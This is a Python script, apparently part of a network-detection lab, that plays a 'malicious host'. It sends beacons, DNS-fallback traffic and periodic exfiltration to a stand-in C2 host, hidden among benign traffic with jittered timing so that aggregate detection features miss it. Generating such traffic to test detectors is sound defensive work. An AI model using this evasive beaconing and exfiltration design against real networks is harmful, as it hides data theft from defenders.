"""Malicious host (lab-only). Beacons/exfil/DNS-fallback to the C2 ONLY, interleaved
with benign-looking traffic to several legitimate destinations. The C2 is just one more
IP among many, so window aggregates (unique_dst_ips, byte ratios) no longer reveal it;
the only signal is the beacon cadence to one destination, buried in multi-dest noise."""
import os
import socket

from common import net
from roles import behaviors

C2_NAME = os.environ.get("C2_HOST", "attacker_c2")
CYCLES = int(os.environ.get("CYCLES", "40"))
EVASION = os.environ.get("EVASION", "none")
DESTS = behaviors.parse_dests(os.environ.get("BENIGN_DESTS", "target_env:8000,ext1:443,ext2:443"))


def _resolve(name: str, fallback: str) -> str:
    try:
        return socket.gethostbyname(name)
    except OSError:
        return fallback


C2_IP = _resolve(C2_NAME, os.environ.get("C2_DNS", "172.30.0.20"))
SELF_IP = os.environ.get("SELF_IP", "172.30.0.30")


def main() -> None:
    rng = net.seed_from_env()
    for c in range(CYCLES):
        for _ in range(rng.randint(2, 5)):           # benign noise to legitimate dests
            behaviors.benign_poll(DESTS, rng)
            net.jittered_sleep(rng.choice([2, 4]), 0.5)
        if behaviors.beacon(C2_NAME, C2_IP, SELF_IP):  # the hidden C2 beacon
            behaviors.dns_fallback(C2_IP, SELF_IP, rng)
        if c % 10 == 9:
            behaviors.exfil(C2_NAME, C2_IP, SELF_IP, rng)
        base, jit = behaviors.beacon_interval(EVASION, rng)
        net.jittered_sleep(base_s=base, jitter_frac=jit)


if __name__ == "__main__":
    main()
